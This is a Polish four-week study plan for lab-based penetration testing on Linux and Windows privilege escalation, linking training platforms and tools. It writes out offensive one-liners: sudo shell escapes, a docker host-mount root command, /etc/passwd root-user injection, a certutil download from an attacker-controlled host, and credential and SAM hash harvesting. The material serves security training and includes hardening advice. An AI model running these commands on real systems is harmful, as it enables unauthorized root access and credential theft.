# Tydzień 25: Eskalacja uprawnień Linux i Windows
pojęcia: eskalacja uprawnień, enumeracja lokalna, LinPEAS, sudo -l, SUID/SGID, capabilities, cron, PATH hijacking, GTFOBins
film: TCM Security — Linux Privilege Escalation (darmowy) | https://www.youtube.com/results?search_query=tcm+linux+privilege+escalation+full+course
projekt: Checklista „Linux privesc” (`20-Sciagi/privesc-linux.md`) + writeup maszyny z eskalacją

## Pon: Enumeracja lokalna i sudo
cel: Po zdobyciu powłoki systematycznie zbierasz informacje o systemie i sprawdzasz `sudo -l`.
### Blok 1
1. Wystartuj pokój [Linux PrivEsc](https://tryhackme.com/room/linuxprivesc) (THM). Po wejściu na maszynę zbierz podstawy: `id`, `hostname`, `uname -a`, `cat /etc/os-release`, `sudo -l`.
2. Zapisz „pierwsze 60 sekund”: kim jestem, jaki system/jądro, co mogę przez sudo, jakie są inne konta (`cat /etc/passwd`).
### Blok 2
1. `sudo -l` pokazuje dozwolone komendy. Dla każdej sprawdź [GTFOBins](https://gtfobins.org) → sekcja „Sudo”.
2. Przećwicz klasyki: `sudo vim -c ':!/bin/bash'`, `sudo find . -exec /bin/bash \;`, `sudo awk 'BEGIN{system("/bin/bash")}'`.
3. Zapisz regułę: każda komenda w `sudo -l` to kandydat na roota, jeśli jest w GTFOBins.
### Źródła
- lab: TryHackMe — Linux PrivEsc | https://tryhackme.com/room/linuxprivesc
- narzędzie: GTFOBins | https://gtfobins.org
- docs: HackTricks — Linux Privilege Escalation | https://hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html
### Zapamiętaj
- `sudo -l` to pierwsza rzecz po zdobyciu powłoki — najszybsza droga do roota.
- GTFOBins pokazuje, jak zwykły program zamienić w powłokę roota, gdy uruchamiasz go przez sudo/SUID.
### Zanotuj
- Twoja checklista „pierwsze 60 sekund” po zdobyciu powłoki.

## Wt: SUID, SGID i capabilities
cel: Znajdujesz i wykorzystujesz pliki z bitem SUID/SGID oraz capabilities.
### Blok 1
1. SUID: `find / -perm -4000 -type f 2>/dev/null`. Porównaj listę z GTFOBins (sekcja „SUID”).
2. Przećwicz na pokoju: SUID na `find`, `nmap` (stary), `cp` (nadpisanie `/etc/passwd`). Zrozum mechanizm każdego.
### Blok 2
1. Capabilities: `getcap -r / 2>/dev/null`. Szukaj `cap_setuid`, np. `python3` z `cap_setuid+ep` → `os.setuid(0)`.
2. SGID i grupy: sprawdź `id` — przynależność do grup `docker`, `lxd`, `disk` to często droga do roota (osobne techniki w HackTricks).
### Źródła
- narzędzie: GTFOBins — Capabilities | https://gtfobins.org
- docs: HackTricks — SUID/Capabilities | https://hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html
- lab: TryHackMe — Linux PrivEsc Arena | https://tryhackme.com/room/linuxprivescarena
### Zapamiętaj
- SUID = program z uprawnieniami właściciela; SUID na GTFOBins = root.
- `getcap -r /` ujawnia capabilities — `cap_setuid` na interpreterze to natychmiastowy root.
### Zanotuj
- Lista „niebezpiecznych” SUID/capabilities z komendą wykorzystania.

## Śr: Automatyzacja — LinPEAS i własny skrypt
cel: Używasz LinPEAS ze zrozumieniem i rozbudowujesz własny skrypt audytu z tygodnia 2.
### Blok 1
1. Pobierz [LinPEAS](https://github.com/peass-ng/PEASS-ng) na maszynę (przez `wget`/`scp` z Twojego serwera `python3 -m http.server`). Uruchom i czytaj wyniki oznaczone czerwono/żółto.
2. Zrozum, że LinPEAS tylko zbiera to, co Ty robisz ręcznie — ucz się rozpoznawać te same tropy.
### Blok 2
1. Rozbuduj swój `perm-audit.sh` o sekcje: capabilities, zapisywalne pliki w PATH, cron, nietypowe procesy (`ps aux`).
2. Porównaj wynik swojego skryptu z LinPEAS — czego Ci brakuje? Dodaj to.
### Źródła
- narzędzie: PEASS-ng (LinPEAS) | https://github.com/peass-ng/PEASS-ng
- narzędzie: LinEnum | https://github.com/rebootuser/LinEnum
- docs: HackTricks — Linux checklist | https://hacktricks.wiki/en/linux-hardening/main-system-information/linux-privilege-escalation-checklist.html
### Zapamiętaj
- Narzędzia PEAS przyspieszają, ale rozumienie tropów (czerwone = ważne) jest Twoje do nauczenia.
- Własny skrypt uczy Cię, czego szukać — to inwestycja w intuicję.
### Zanotuj
- Rozbudowany skrypt audytu i różnice względem LinPEAS.

## Czw: Cron, PATH hijacking i zapisywalne pliki
cel: Wykorzystujesz źle skonfigurowane zadania cron i podatny PATH.
### Blok 1
1. Cron: `cat /etc/crontab`, `ls -la /etc/cron.*`. Szukaj skryptów uruchamianych przez root, do których możesz pisać albo które wołają program po względnej ścieżce.
2. Przećwicz: skrypt roota wywołuje `backup` bez pełnej ścieżki → podłóż własny `backup` w zapisywalnym katalogu z PATH.
### Blok 2
1. PATH hijacking: gdy SUID-owy program wywołuje komendę bez ścieżki, ustaw `PATH` tak, by trafił na Twój plik.
2. Zapisywalne pliki wrażliwe: `/etc/passwd` zapisywalny → dodaj użytkownika z UID 0. Hasło generujesz `openssl passwd`.
### Źródła
- narzędzie: crontab.guru | https://crontab.guru
- docs: HackTricks — Cron/PATH | https://hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html
- lab: TryHackMe — Linux PrivEsc | https://tryhackme.com/room/linuxprivesc
### Zapamiętaj
- Cron roota + zapisywalny skrypt/katalog = root po minucie.
- Program wołający komendę bez pełnej ścieżki jest podatny na PATH hijacking.
### Zanotuj
- Techniki cron/PATH z przykładami.

## Sob: Pełna maszyna z eskalacją
cel: Przechodzisz maszynę od rekonesansu do roota, ćwicząc cały łańcuch.
### Blok 1
1. Wybierz łatwą maszynę z eskalacją (np. [Basic Pentesting](https://tryhackme.com/room/basicpentestingjt) albo kolejną z Jr Penetration Tester). Rekonesans swoim skryptem.
2. Dostęp początkowy (słabe hasło/usługa), potem powłoka.
### Blok 2
1. Enumeracja lokalna (checklista + LinPEAS), znajdź wektor eskalacji, zdobądź roota.
### Blok 3
1. Napisz writeup z naciskiem na część eskalacji: co enumerowałeś, co znalazłeś, dlaczego zadziałało.
### Blok 4
1. Dokończ writeup i dopisz do checklisty Linux privesc to, czego się nauczyłeś.
### Źródła
- lab: TryHackMe — Jr Penetration Tester path | https://tryhackme.com/path/outline/jrpenetrationtester
- film: IppSec — privesc na maszynach | https://ippsec.rocks
- docs: HackTricks — Linux PE | https://hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html
### Zapamiętaj
- Enumeracja > exploity: większość eskalacji to znalezienie błędnej konfiguracji, nie 0-day.
- Checklista privesc rośnie z każdą maszyną — to Twój najcenniejszy dokument.
### Zanotuj
- Writeup maszyny i aktualizacja checklisty.

# Tydzień 26: Eskalacja uprawnień Linux i Windows (2)
pojęcia: jądro i exploity kernela, NFS no_root_squash, wildcardy w tar/cron, LD_PRELOAD, grupa docker/lxd, stabilizacja powłoki, pivot wstęp
film: Linux privesc — zaawansowane wektory | https://www.youtube.com/results?search_query=linux+privilege+escalation+advanced+techniques
projekt: Writeup drugiej maszyny Linux + rozbudowa checklisty o wektory zaawansowane

## Pon: Exploity jądra i wersje
cel: Rozpoznajesz podatne jądro i rozumiesz ryzyko exploitów kernela.
### Blok 1
1. `uname -r`, `cat /etc/os-release`. Sprawdź znane exploity (np. DirtyCow, DirtyPipe, pwnkit/PwnKit) pod wersję.
2. `searchsploit linux kernel X.Y`. Zrozum: exploity kernela bywają niestabilne i mogą wywrócić system — ostatnia deska ratunku.
### Blok 2
1. Pwnkit (CVE-2021-4034, polkit): sprawdź obecność `pkexec` z SUID. To niemal uniwersalny privesc na starszych systemach — przećwicz na maszynie podatnej.
2. Zapisz zasadę: najpierw błędy konfiguracji, exploit kernela dopiero gdy nic innego nie działa.
### Źródła
- narzędzie: searchsploit / Exploit-DB | https://www.exploit-db.com
- docs: HackTricks — Kernel exploits | https://hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html
- strona: CVE / NVD | https://nvd.nist.gov
### Zapamiętaj
- Exploit kernela = duże ryzyko dla stabilności; używaj świadomie i na końcu.
- Pwnkit/PwnKit to częsty, niemal uniwersalny privesc na starszych dystrybucjach.
### Zanotuj
- Jak dopasować exploit kernela do wersji i dlaczego to ryzykowne.

## Wt: NFS, wildcardy i LD_PRELOAD
cel: Wykorzystujesz mniej oczywiste błędy konfiguracji.
### Blok 1
1. NFS `no_root_squash`: `cat /etc/exports`. Jeśli udział ma `no_root_squash`, zamontuj go u siebie, podłóż SUID-owy plik roota.
2. Wildcard injection: cron/skrypt z `tar *` albo `chown *` w katalogu, gdzie możesz tworzyć pliki → wstrzyknięcie opcji.
### Blok 2
1. LD_PRELOAD/LD_LIBRARY_PATH: gdy `sudo -l` zachowuje te zmienne (`env_keep`), załaduj własną bibliotekę z `_init`.
2. Przećwicz jeden z tych wektorów na odpowiednim pokoju/maszynie.
### Źródła
- docs: HackTricks — NFS/Wildcards/LD_PRELOAD | https://hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html
- lab: TryHackMe — Linux PrivEsc Arena | https://tryhackme.com/room/linuxprivescarena
- artykuł: GTFOBins | https://gtfobins.org
### Zapamiętaj
- `no_root_squash` w NFS pozwala stworzyć SUID-owy plik roota z poziomu klienta.
- Wildcard `*` w komendzie roota można zamienić w opcje (argument injection).
### Zanotuj
- Trzy zaawansowane wektory z warunkiem, kiedy działają.

## Śr: Grupy docker/lxd i skrypt pivota
cel: Wykorzystujesz niebezpieczne grupy i przygotowujesz się do pivotingu.
### Blok 1
1. Grupa `docker`: `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` = root. Grupa `lxd`: montujesz host w kontenerze.
2. Zrozum: członkostwo w tych grupach jest równoznaczne z rootem.
### Blok 2
1. Pivoting (wstęp): po zdobyciu maszyny w sieci wewnętrznej chcesz dosięgnąć kolejne. Poznaj `ssh -L`/`-D` (tunel) i narzędzia `chisel`, `ligolo-ng`.
2. Przećwicz prosty tunel SSH do usługi dostępnej tylko lokalnie na maszynie.
### Źródła
- docs: HackTricks — docker/lxd group | https://hacktricks.wiki/en/linux-hardening/user-information/interesting-groups-linux-pe/index.html
- narzędzie: chisel | https://github.com/jpillora/chisel
- narzędzie: ligolo-ng | https://github.com/nicocha30/ligolo-ng
### Zapamiętaj
- Grupy `docker`, `lxd`, `disk` to w praktyce root — zawsze sprawdzaj `id`.
- Pivoting to dostęp do sieci widzianej przez przejętą maszynę — kluczowy przy AD.
### Zanotuj
- Komendy privesc przez grupy + podstawy tunelowania SSH.

## Czw: Stabilizacja, transfer plików i porządek pracy
cel: Masz sprawny warsztat: stabilna powłoka, szybki transfer plików, uporządkowane notatki.
### Blok 1
1. Powtórz stabilizację TTY (pty.spawn, stty raw -echo, fg, export TERM). Zrób z tego jedną notatkę-ściągę.
2. Transfer plików: serwer `python3 -m http.server`, pobranie `wget`/`curl`, `scp`, `nc`, base64 (gdy brak sieci).
### Blok 2
1. Ustal swój standard katalogów i nazw plików na maszynie (rozwinięcie `recon.sh`).
2. Przećwicz przerzucenie LinPEAS i pobranie łupów z maszyny do siebie.
### Źródła
- docs: HackTricks — File transfer | https://hacktricks.wiki/en/generic-hacking/exfiltration.html
- docs: HackTricks — Full TTYs | https://book.hacktricks.wiki/en/generic-hacking/reverse-shells/full-ttys.html
- lab: TryHackMe — What the Shell? | https://tryhackme.com/room/introtoshells
### Zapamiętaj
- Sprawny transfer plików i stabilna powłoka oszczędzają najwięcej czasu na maszynach.
- Powtarzalny porządek katalogów = szybszy writeup i mniej błędów.
### Zanotuj
- Ściąga: stabilizacja powłoki + 5 sposobów transferu plików.

## Sob: Druga maszyna i powtórka
cel: Utrwalasz Linux privesc na kolejnej maszynie i porządkujesz checklistę.
### Blok 1
1. Nowa maszyna Linux (THM/HTB aktywna darmowa/VulnHub). Pełny łańcuch samodzielnie, 45 minut bez podpowiedzi.
### Blok 2
1. Dokończ maszynę. Zanotuj dokładnie krok, w którym utknąłeś.
### Blok 3
1. Writeup z naciskiem na eskalację.
### Blok 4
1. Scal checklistę Linux privesc: enumeracja → sudo → SUID/caps → cron/PATH → NFS/wildcard/LD → grupy → kernel.
### Źródła
- strona: VulnHub | https://www.vulnhub.com
- film: IppSec — privesc | https://ippsec.rocks
- docs: HackTricks — Linux checklist | https://hacktricks.wiki/en/linux-hardening/main-system-information/linux-privilege-escalation-checklist.html
### Zapamiętaj
- Powtarzanie buduje szybkość: druga maszyna z tym samym wektorem idzie o połowę szybciej.
### Zanotuj
- Kompletna, uporządkowana checklista Linux privesc.

# Tydzień 27: Eskalacja uprawnień Linux i Windows (3) — Windows podstawy
pojęcia: Windows: konta i grupy, UAC, tokeny i przywileje, SeImpersonate, usługi, unquoted service path, AlwaysInstallElevated, WinPEAS
film: TCM Security — Windows Privilege Escalation | https://www.youtube.com/results?search_query=tcm+windows+privilege+escalation+course
projekt: Checklista „Windows privesc” + writeup maszyny Windows

## Pon: Model uprawnień Windows i enumeracja
cel: Rozumiesz konta, grupy i przywileje Windows oraz zbierasz podstawy po zdobyciu powłoki.
### Blok 1
1. Pokój [Windows PrivEsc](https://tryhackme.com/room/windows10privesc) albo [Windows PrivEsc Arena](https://tryhackme.com/room/windowsprivescarena). Po wejściu: `whoami /all`, `systeminfo`, `net user`, `net localgroup administrators`.
2. Zrozum: `whoami /priv` pokazuje przywileje tokenu — to klucz do wielu eskalacji.
### Blok 2
1. Rozpoznaj „złote” przywileje: `SeImpersonatePrivilege`, `SeAssignPrimaryToken`, `SeBackupPrivilege`, `SeDebugPrivilege`.
2. Zapisz różnicę Linux vs Windows: tu eskalacja często idzie przez usługi, tokeny i błędne ACL, nie SUID.
### Źródła
- lab: TryHackMe — Windows PrivEsc | https://tryhackme.com/room/windows10privesc
- docs: HackTricks — Windows Local Privilege Escalation | https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html
- narzędzie: lolbas-project | https://lolbas-project.github.io
### Zapamiętaj
- `whoami /all` i `whoami /priv` to pierwszy krok na Windows — pokazują grupy i przywileje.
- `SeImpersonatePrivilege` to jedna z najczęstszych dróg do SYSTEM (rodzina Potato).
### Zanotuj
- Mapa kont/grup Windows i lista „złotych” przywilejów.

## Wt: Usługi, unquoted path i AlwaysInstallElevated
cel: Wykorzystujesz błędnie skonfigurowane usługi i ustawienia instalatora.
### Blok 1
1. Usługi: `sc query`, uprawnienia do usługi (`accesschk`), możliwość podmiany binarki (`BINARY_PATH_NAME`) albo restartu.
2. Unquoted service path: ścieżka ze spacją bez cudzysłowów → podłóż `C:\Program.exe`. Znajdź: `wmic service get name,pathname | findstr /i /v "C:\Windows"`.
### Blok 2
1. AlwaysInstallElevated: `reg query HKLM\...\Installer /v AlwaysInstallElevated` i to samo w HKCU. Oba `1` → instalujesz MSI jako SYSTEM (`msfvenom` MSI).
2. Przećwicz co najmniej jeden z tych wektorów na pokoju.
### Źródła
- docs: HackTricks — Windows services | https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html
- narzędzie: Sysinternals accesschk | https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk
- lab: TryHackMe — Windows PrivEsc Arena | https://tryhackme.com/room/windowsprivescarena
### Zapamiętaj
- Usługa, której binarkę możesz nadpisać, uruchamia Twój kod jako konto usługi (często SYSTEM).
- Unquoted service path i AlwaysInstallElevated to klasyczne błędy konfiguracji Windows.
### Zanotuj
- Techniki na usługi i rejestr z komendami wykrywającymi.

## Śr: Tokeny, Potato i WinPEAS
cel: Rozumiesz rodzinę ataków „Potato” i używasz WinPEAS.
### Blok 1
1. SeImpersonate → rodzina Potato (JuicyPotato, PrintSpoofer, GodPotato). Przećwicz PrintSpoofer/GodPotato na maszynie z tym przywilejem.
2. Zrozum ideę: nadużycie uwierzytelniania usług do podszycia się pod SYSTEM.
### Blok 2
1. [WinPEAS](https://github.com/peass-ng/PEASS-ng): przerzuć na maszynę i uruchom. Czytaj wyniki jak na Linuksie — kolory = priorytety.
2. Powiąż wyniki WinPEAS z wektorami, które już znasz (usługi, rejestr, przywileje).
### Źródła
- narzędzie: PEASS-ng (WinPEAS) | https://github.com/peass-ng/PEASS-ng
- narzędzie: PrintSpoofer / GodPotato | https://github.com/BeichenDream/GodPotato
- docs: HackTricks — SeImpersonate | https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.html
### Zapamiętaj
- `SeImpersonatePrivilege` + narzędzie Potato = SYSTEM; to częsty finał na maszynach z usługami web/SQL.
- WinPEAS automatyzuje enumerację Windows, ale tropy rozpoznajesz sam.
### Zanotuj
- Kiedy który „Potato” i jak rozpoznać przywilej.

## Czw: Hasła, hashe i transfer na Windows
cel: Szukasz poświadczeń na systemie Windows i sprawnie przerzucasz narzędzia.
### Blok 1
1. Szukanie haseł: pliki `unattend.xml`, `web.config`, historia PowerShell, rejestr (autologon), `cmdkey /list`.
2. Hashe: lokalna baza SAM (wymaga SYSTEM) — koncepcyjnie, bo wrócisz do tego przy AD. Narzędzia: `reg save`, potem offline.
### Blok 2
1. Transfer: `certutil -urlcache -f http://TY/plik.exe plik.exe`, PowerShell `iwr`, SMB. Omijanie AV to osobny, zaawansowany temat — na maszynach CTF zwykle niepotrzebne.
2. Przećwicz pobranie i uruchomienie WinPEAS oraz narzędzia Potato.
### Źródła
- docs: HackTricks — Windows credentials | https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html
- narzędzie: lolbas-project (certutil itp.) | https://lolbas-project.github.io
- docs: Microsoft — PowerShell Invoke-WebRequest | https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-webrequest
### Zapamiętaj
- Poświadczenia leżą w plikach konfiguracyjnych, historii i rejestrze — przeszukuj je systematycznie.
- `certutil` i PowerShell `iwr` to standardowe sposoby przerzucenia narzędzi na Windows.
### Zanotuj
- Lista miejsc, gdzie szukać haseł na Windows.

## Sob: Maszyna Windows samodzielnie
cel: Przechodzisz maszynę Windows od wejścia do SYSTEM.
### Blok 1
1. Maszyna z usługą webową na Windows (np. z Jr Penetration Tester albo aktywna HTB). Rekonesans, dostęp początkowy (np. upload/SQLi na usłudze).
### Blok 2
1. Enumeracja (WinPEAS + checklista), wybór wektora, eskalacja do SYSTEM.
### Blok 3
1. Writeup z częścią Windows privesc.
### Blok 4
1. Scal checklistę Windows privesc i dopisz, czego się nauczyłeś.
### Źródła
- lab: HTB — aktywne maszyny Windows | https://app.hackthebox.com
- film: IppSec — Windows privesc | https://ippsec.rocks
- docs: HackTricks — Windows checklist | https://book.hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html
### Zapamiętaj
- Windows privesc to głównie usługi, tokeny i poświadczenia — inny zestaw nawyków niż Linux.
### Zanotuj
- Checklista Windows privesc i writeup.

# Tydzień 28: Eskalacja uprawnień (4) — utrwalenie i metoda
pojęcia: powtarzalna metodyka privesc, porównanie Linux vs Windows, PowerShell podstawy, enumeracja bez narzędzi, raport z rekomendacjami hardeningu
film: PowerShell dla pentesterów | https://www.youtube.com/results?search_query=powershell+for+pentesters+basics
projekt: Jeden dokument „Privesc playbook” (Linux + Windows) + 2 writeupy

## Pon: PowerShell w praktyce
cel: Czujesz się swobodnie w PowerShellu na tyle, by enumerować i automatyzować na Windows.
### Blok 1
1. Podstawy: `Get-Help`, `Get-Command`, potoki obiektowe (`Get-Service | Where-Object {$_.Status -eq 'Running'}`), `Select-Object`, `Format-List`.
2. Enumeracja: `Get-LocalUser`, `Get-LocalGroupMember Administrators`, `Get-Process`, `Get-CimInstance Win32_Service`.
### Blok 2
1. Napisz krótki skrypt PowerShell, który wypisuje: użytkownika, grupy, usługi z nie-standardowej ścieżki, zadania harmonogramu.
2. Zrozum politykę wykonania (`Get-ExecutionPolicy`) i jej obejścia na maszynach testowych (`-ep bypass`).
### Źródła
- kurs: Microsoft Learn — PowerShell | https://learn.microsoft.com/en-us/powershell/scripting/learn/ps101/00-introduction
- docs: HackTricks — PowerShell | https://book.hacktricks.wiki/en/windows-hardening/basic-powershell-for-pentesters/index.html
- film: PowerShell dla pentesterów | https://www.youtube.com/results?search_query=powershell+for+pentesters
### Zapamiętaj
- PowerShell operuje na obiektach, nie tekście — `Where-Object`/`Select-Object` zastępują grep/cut.
- Enumeracja Windows bez zewnętrznych narzędzi (sam PowerShell) bywa jedyną opcją.
### Zanotuj
- Ściąga PowerShell: 15 komend do enumeracji.

## Wt: Enumeracja „z ręki” bez narzędzi
cel: Potrafisz eskalować, gdy nie możesz wgrać LinPEAS/WinPEAS.
### Blok 1
1. Linux bez narzędzi: przejdź swoją checklistę komendami wbudowanymi (`find`, `getcap`, `crontab -l`, `cat` konfigów).
2. Windows bez narzędzi: `whoami /all`, `sc query`, `reg query`, `schtasks`, przeszukiwanie plików (`findstr /si password *.txt`).
### Blok 2
1. Zrób „tryb offline” swojej checklisty — same wbudowane komendy, gotowe do skopiowania.
2. Przećwicz na maszynie, udając, że nie masz dostępu do internetu z celu.
### Źródła
- docs: HackTricks — Linux PE checklist | https://hacktricks.wiki/en/linux-hardening/main-system-information/linux-privilege-escalation-checklist.html
- docs: HackTricks — Windows PE checklist | https://book.hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html
- narzędzie: GTFOBins / LOLBAS | https://lolbas-project.github.io
### Zapamiętaj
- Umiejętność enumeracji wbudowanymi komendami odróżnia operatora od „klikacza narzędzi”.
- Na egzaminie i w realnej pracy nie zawsze wgrasz PEAS — checklista „offline” jest nieoceniona.
### Zanotuj
- Checklista privesc w wersji „tylko wbudowane komendy” (Linux i Windows).

## Śr: Automatyzacja i własne narzędzie
cel: Scalasz swoje skrypty w jedno narzędzie enumeracyjne z czytelnym raportem.
### Blok 1
1. Połącz `perm-audit.sh` (Linux) i skrypt PowerShell (Windows) w repo `privesc-helper` z README i przykładami.
2. Dodaj tryb „tylko czytaj” i jasne oznaczenia priorytetów (co sprawdzić najpierw).
### Blok 2
1. Dodaj do repo swoją checklistę jako `CHECKLIST.md` — to jednocześnie dokumentacja i pozycja portfolio.
2. Commit, README, przykładowy wynik.
### Źródła
- narzędzie: PEASS-ng (wzór) | https://github.com/peass-ng/PEASS-ng
- docs: ShellCheck | https://www.shellcheck.net
- docs: PowerShell best practices | https://learn.microsoft.com/en-us/powershell/scripting/dev-cross-plat/writing-portable-modules
### Zapamiętaj
- Własne narzędzie enumeracyjne + checklista to świetna pozycja portfolio i realna pomoc na maszynach.
### Zanotuj
- Struktura repo `privesc-helper`.

## Czw: Raport z rekomendacjami hardeningu
cel: Patrzysz na eskalację oczami obrońcy i piszesz rekomendacje.
### Blok 1
1. Weź jedną maszynę, którą przeszedłeś, i dla każdego wektora eskalacji napisz rekomendację naprawy (np. „usuń SUID z X”, „cudzysłowy w ścieżce usługi”).
2. To ćwiczenie przyda się w raporcie na egzamin i w rozmowie o pracę (pokazujesz myślenie obronne).
### Blok 2
1. Zbierz rekomendacje w notatkę „Hardening: Linux i Windows” — mini-przewodnik obrony.
### Źródła
- docs: CIS Benchmarks (hardening) | https://www.cisecurity.org/cis-benchmarks
- docs: Microsoft — Security baselines | https://learn.microsoft.com/en-us/windows/security/operating-system-security/device-management/windows-security-configuration-framework/windows-security-baselines
- docs: HackTricks — hardening | https://book.hacktricks.wiki
### Zapamiętaj
- Pentester, który umie doradzić naprawę, jest wart więcej niż ten, który tylko „włamuje się”.
- Każdy wektor ataku ma konkretną, prostą rekomendację obronną.
### Zanotuj
- Mini-przewodnik hardeningu (Linux + Windows).

## Sob: Dwie maszyny i samoocena privesc
cel: Utrwalasz privesc i oceniasz, czy jesteś gotowy na Active Directory.
### Blok 1
1. Maszyna 1 (Linux) samodzielnie, z naciskiem na szybkość enumeracji.
### Blok 2
1. Maszyna 2 (Windows) samodzielnie.
### Blok 3
1. Writeup lepszej z dwóch.
### Blok 4
1. Samoocena: które wektory privesc robisz z pamięci, które z checklisty? Zaplanuj powtórki. Przeczytaj cele tygodnia 29 (Active Directory).
### Źródła
- lab: TryHackMe — Jr Penetration Tester | https://tryhackme.com/path/outline/jrpenetrationtester
- strona: VulnHub | https://www.vulnhub.com
- film: IppSec | https://ippsec.rocks
### Zapamiętaj
- Przed AD chcesz mieć privesc „w palcach” — na maszynach AD to tylko jeden z wielu kroków.
### Zanotuj
- Samoocena privesc i plan powtórek.
